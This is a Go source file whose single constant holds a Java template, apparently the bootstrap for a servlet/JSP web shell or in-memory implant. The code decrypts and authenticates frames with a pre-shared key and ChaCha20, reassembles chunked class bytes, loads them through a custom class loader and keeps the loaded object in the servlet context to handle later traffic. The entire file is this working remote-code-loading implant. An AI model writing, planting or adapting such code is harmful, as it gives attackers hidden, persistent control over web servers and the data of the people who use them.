package hooks

const javaBootstrapTemplate = `
private static volatile byte[] nnPsk, nnSite, nnPRK, nnBootID;
private static volatile byte[][] nnKeys = new byte[5][];
private static final String[] nnReplay = new String[256];
private static int nnReplayPos;
private static final NNStage[] nnTransfers = new NNStage[4];
private static final java.security.SecureRandom nnRandom = new java.security.SecureRandom();

private static final class NNStage {
String transferID, className, digest;
ByteArrayOutputStream payload;
int next, length;
boolean compressed;
long touched;
}

private static byte[] nnHmac(byte[] key, byte[] value, int len) throws Exception {
javax.crypto.Mac mac = javax.crypto.Mac.getInstance("HmacSHA256");
mac.init(new javax.crypto.spec.SecretKeySpec(key, "HmacSHA256"));
mac.update(value, 0, len);
return mac.doFinal();
}

private static void nnInitStub() throws Exception {
if (nnPRK != null) return;
synchronized (NN_LOCK) {
if (nnPRK != null) return;
nnPsk = nnHexToBytes(NN_PSK_HEX);
nnSite = nnHexToBytes(NN_SITE_BASE_ID_HEX);
nnPRK = nnHmac(nnSite, nnPsk, nnPsk.length);
String[] labels = new String[]{"magic", "c2e/enc", "c2e/mac", "e2c/enc", "e2c/mac"};
for (int i = 0; i < labels.length; i++) {
byte[] lb = nnUTF8Bytes("nnep2/" + labels[i] + "\u0001");
nnKeys[i] = nnHmac(nnPRK, lb, lb.length);
}
nnKeys[0] = nnSlice(nnKeys[0], 0, 2);
nnBootID = new byte[8];
nnRandom.nextBytes(nnBootID);
}
}

private static int nnReadInt(byte[] v, int o) {
return ((v[o] & 255) << 24) | ((v[o + 1] & 255) << 16) | ((v[o + 2] & 255) << 8) | (v[o + 3] & 255);
}

private static void nnWriteInt(byte[] v, int o, int n) {
v[o] = (byte) (n >>> 24);
v[o + 1] = (byte) (n >>> 16);
v[o + 2] = (byte) (n >>> 8);
v[o + 3] = (byte) n;
}

private static int nnReadLE(byte[] v, int o) {
return (v[o] & 255) | ((v[o + 1] & 255) << 8) | ((v[o + 2] & 255) << 16) | ((v[o + 3] & 255) << 24);
}

private static void nnRound(int[] w, int a, int b, int c, int d) {
w[a] += w[b]; w[d] = Integer.rotateLeft(w[d] ^ w[a], 16);
w[c] += w[d]; w[b] = Integer.rotateLeft(w[b] ^ w[c], 12);
w[a] += w[b]; w[d] = Integer.rotateLeft(w[d] ^ w[a], 8);
w[c] += w[d]; w[b] = Integer.rotateLeft(w[b] ^ w[c], 7);
}

private static byte[] nnChaCha20(byte[] key, byte[] nonce, byte[] src, int off, int len) {
int[] st = new int[]{0x61707865, 0x3320646e, 0x79622d32, 0x6b206574, 0, 0, 0, 0, 0, 0, 0, 0, 1,
nnReadLE(nonce, 0), nnReadLE(nonce, 4), nnReadLE(nonce, 8)};
for (int i = 0; i < 8; i++) st[4 + i] = nnReadLE(key, i * 4);
int[] wk = new int[16];
byte[] out = new byte[len];
for (int pos = 0; pos < len; pos += 64) {
System.arraycopy(st, 0, wk, 0, 16);
for (int r = 0; r < 10; r++) {
nnRound(wk, 0, 4, 8, 12); nnRound(wk, 1, 5, 9, 13);
nnRound(wk, 2, 6, 10, 14); nnRound(wk, 3, 7, 11, 15);
nnRound(wk, 0, 5, 10, 15); nnRound(wk, 1, 6, 11, 12);
nnRound(wk, 2, 7, 8, 13); nnRound(wk, 3, 4, 9, 14);
}
int cnt = Math.min(64, len - pos);
for (int i = 0; i < cnt; i++) out[pos + i] = (byte) (src[off + pos + i] ^ ((wk[i >>> 2] + st[i >>> 2]) >>> ((i & 3) << 3)));
st[12]++;
}
return out;
}

private static String nnKeyText(byte[] value) throws Exception { return new String(value, "ISO-8859-1"); }

private static boolean nnAccept(byte[] nonce) throws Exception {
String key = nnKeyText(nonce);
synchronized (NN_LOCK) {
for (int i = 0; i < 256; i++) if (key.equals(nnReplay[i])) return false;
nnReplay[nnReplayPos] = key;
nnReplayPos = (nnReplayPos + 1) & 255;
return true;
}
}

private static Object[] nnUnpackStub(byte[] wire) throws Exception {
nnInitStub();
if (wire.length < 72 || wire.length > NN_MAX_WIRE_FRAME || wire[0] != nnKeys[0][0] || wire[1] != nnKeys[0][1]) return null;
if (((wire[2] & 255) >>> 4) != 2 || (wire[2] & 15) > 7 || (wire[3] & 1) != 0 || !java.security.MessageDigest.isEqual(nnSlice(wire, 4, 16), nnSite)) return null;
int length = nnReadInt(wire, 52);
if (length < 0 || length != wire.length - 72 || nnReadInt(wire, 48) != 0) return null;
long skew = System.currentTimeMillis() / 1000L - (nnReadInt(wire, 20) & 0xffffffffL);
if (skew < -120L || skew > 120L) return null;
if (!java.security.MessageDigest.isEqual(nnSlice(nnHmac(nnKeys[2], wire, wire.length - 16), 0, 16), nnSlice(wire, wire.length - 16, wire.length))) return null;
byte[] nonce = nnSlice(wire, 20, 32);
if (!nnAccept(nonce)) return null;
return new Object[]{Integer.valueOf(wire[2] & 15), Integer.valueOf(wire[3] & 255), nnSlice(wire, 32, 48), nonce,
nnChaCha20(nnKeys[1], nonce, wire, 56, length), nnSlice(wire, 16, 20)};
}

private static byte[] nnPackStub(int mode, int flags, Object[] request, byte[] plain) throws Exception {
byte[] nonce = new byte[12], out = new byte[72 + plain.length];
nnRandom.nextBytes(nonce);
nnWriteInt(nonce, 0, (int) (System.currentTimeMillis() / 1000L));
out[0] = nnKeys[0][0];
out[1] = nnKeys[0][1];
out[2] = (byte) (32 | mode);
out[3] = (byte) flags;
System.arraycopy(nnSite, 0, out, 4, 12);
System.arraycopy((byte[]) request[5], 0, out, 16, 4);
System.arraycopy(nonce, 0, out, 20, 12);
System.arraycopy((byte[]) request[2], 0, out, 32, 16);
nnWriteInt(out, 52, plain.length);
byte[] enc = nnChaCha20(nnKeys[3], nonce, plain, 0, plain.length);
System.arraycopy(enc, 0, out, 56, enc.length);
System.arraycopy(nnHmac(nnKeys[4], out, out.length - 16), 0, out, out.length - 16, 16);
return out;
}

private static byte[] nnError(Object[] request, String code) throws Exception {
byte[] msg = nnUTF8Bytes(code), plain = new byte[6 + msg.length];
nnWriteInt(plain, 0, 0x4e4e4253);
plain[4] = 1;
plain[5] = (byte) 0xff;
System.arraycopy(msg, 0, plain, 6, msg.length);
return nnPackStub(0, 0x31, request, plain);
}

private static byte[] nnAck(Object[] request, int status, int next) throws Exception {
byte[] plain = new byte[]{'N', 'N', 'B', 'S', 1, (byte) status, (byte) (next >>> 8), (byte) next};
return nnPackStub(0, 0x21, request, plain);
}

private static byte[] nnExpand(byte[] payload, boolean compressed, byte[] digest) throws Exception {
byte[] raw = payload;
if (compressed) {
java.util.zip.GZIPInputStream input = new java.util.zip.GZIPInputStream(new ByteArrayInputStream(payload));
ByteArrayOutputStream output = new ByteArrayOutputStream();
byte[] buffer = new byte[4096];
int count;
while ((count = input.read(buffer)) >= 0) {
output.write(buffer, 0, count);
if (output.size() > 262144) { input.close(); return null; }
}
input.close();
raw = output.toByteArray();
}
return raw.length <= 262144 && java.security.MessageDigest.isEqual(java.security.MessageDigest.getInstance("SHA-256").digest(raw), digest) ? raw : null;
}

private static Object nnCreate(byte[] raw, String className, Object request, ServletContext application) throws Exception {
if (!className.matches("[A-Za-z_$][A-Za-z0-9_$]*(\\.[A-Za-z_$][A-Za-z0-9_$]*)*")) throw new IllegalArgumentException("invalid connector class name");
NNBridgeLoader loader = new NNBridgeLoader(Thread.currentThread().getContextClassLoader());
Class<?> connectorType = loader.define(className, raw);
int flags = nnJakartaRequest(request.getClass()) ? NN_TRACK_JAKARTA_JSP : NN_TRACK_JSP;
return connectorType.getConstructor(byte[].class, byte[].class, Integer.TYPE, Object.class).newInstance(
nnPsk, nnSite, Integer.valueOf(flags), nnHostHook(application));
}

private static byte[] nnStage(Object[] request, byte[] plain, Object servletRequest, ServletContext application) throws Exception {
if (plain.length < 56 || nnReadInt(plain, 0) != 0x4e4e4253 || plain[4] != 1) return nnError(request, "chunk_invalid");
int operation = plain[5] & 255, compression = plain[6] & 255, metadataLength = plain[7] & 255;
int meta = nnReadInt(plain, 16), index = meta >>> 16, total = meta & 65535, length = nnReadInt(plain, 20);
if (total < 1 || total > 64 || index >= total || length < 1 || length > 262144 || metadataLength < 1 || metadataLength > 128
|| compression > 1 || plain.length < 56 + metadataLength) return nnError(request, "chunk_invalid");
String transferID = nnKeyText(nnSlice(plain, 8, 16)), digest = nnKeyText(nnSlice(plain, 24, 56));
String className = nnUTF8String(plain, 56, metadataLength);
byte[] payload = nnSlice(plain, 56 + metadataLength, plain.length);
if (operation == 2) {
if (index != 0 || total != 1 || payload.length < 4 + length + 72 || nnReadInt(payload, 0) != length) return nnError(request, "chunk_invalid");
try {
byte[] raw = nnExpand(nnSlice(payload, 4, 4 + length), compression == 1, nnSlice(plain, 24, 56));
if (raw == null) return nnError(request, "digest_mismatch");
byte[] outWire = nnInvoke(nnCreate(raw, className, servletRequest, application), nnSlice(payload, 4 + length, payload.length), (int) (System.currentTimeMillis() / 1000L));
return outWire != null ? outWire : nnError(request, "load_failed");
} catch (Throwable failure) { return nnError(request, "load_failed"); }
}
if (operation != 1) return nnError(request, "chunk_invalid");
synchronized (NN_LOCK) {
if (application.getAttribute(NN_ATTR_KEY) != null) return nnAck(request, 1, 0);
long now = System.currentTimeMillis();
NNStage transfer = null;
int free = -1, transferSlot = -1;
for (int slot = 0; slot < nnTransfers.length; slot++) {
NNStage candidate = nnTransfers[slot];
if (candidate != null && now - candidate.touched > 60000L) { nnTransfers[slot] = null; candidate = null; }
if (candidate == null) free = slot;
else if (candidate.transferID.equals(transferID)) { transfer = candidate; transferSlot = slot; }
}
if (transfer == null) {
if (index != 0 || free < 0) return nnError(request, "chunk_invalid");
transferSlot = free;
transfer = new NNStage();
transfer.transferID = transferID;
transfer.className = className;
transfer.digest = digest;
transfer.payload = new ByteArrayOutputStream(length);
transfer.length = length;
transfer.compressed = compression == 1;
nnTransfers[free] = transfer;
}
if (transfer.next != index || transfer.length != length || transfer.compressed != (compression == 1)
|| !transfer.digest.equals(digest) || !transfer.className.equals(className) || transfer.payload.size() + payload.length > length) {
nnTransfers[transferSlot] = null;
return nnError(request, "chunk_invalid");
}
transfer.payload.write(payload, 0, payload.length);
transfer.next++;
transfer.touched = now;
if (index + 1 < total) return nnAck(request, 0, index + 1);
nnTransfers[transferSlot] = null;
if (transfer.payload.size() != length) return nnError(request, "chunk_invalid");
try {
byte[] raw = nnExpand(transfer.payload.toByteArray(), transfer.compressed, nnSlice(plain, 24, 56));
if (raw == null) return nnError(request, "digest_mismatch");
Object created = nnCreate(raw, transfer.className, servletRequest, application);
if (application.getAttribute(NN_ATTR_KEY) == null) application.setAttribute(NN_ATTR_KEY, created);
return nnAck(request, 1, 0);
} catch (Throwable failure) { return nnError(request, "load_failed"); }
}
}

private static byte[] nnBootstrapProcess(byte[] wire, Object servletRequest, ServletContext application) throws Exception {
Object active = application.getAttribute(NN_ATTR_KEY);
if (active != null && (wire[3] & 0x20) == 0) return nnInvoke(active, wire, (int) (System.currentTimeMillis() / 1000L));
Object[] request = nnUnpackStub(wire);
if (request == null) return null;
if ((((Integer) request[1]).intValue() & 0x20) != 0) return nnStage(request, (byte[]) request[4], servletRequest, application);
byte[] challenge = new byte[24];
System.arraycopy(nnUTF8Bytes("NNBS\u0001"), 0, challenge, 0, 5);
challenge[5] = 1;
challenge[6] = 5;
nnWriteInt(challenge, 8, nnJakartaRequest(servletRequest.getClass()) ? NN_TRACK_JAKARTA_JSP : NN_TRACK_JSP);
nnWriteInt(challenge, 12, 262144);
System.arraycopy(nnBootID, 0, challenge, 16, 8);
return nnPackStub(((Integer) request[0]).intValue(), 0x31, request, challenge);
}
`
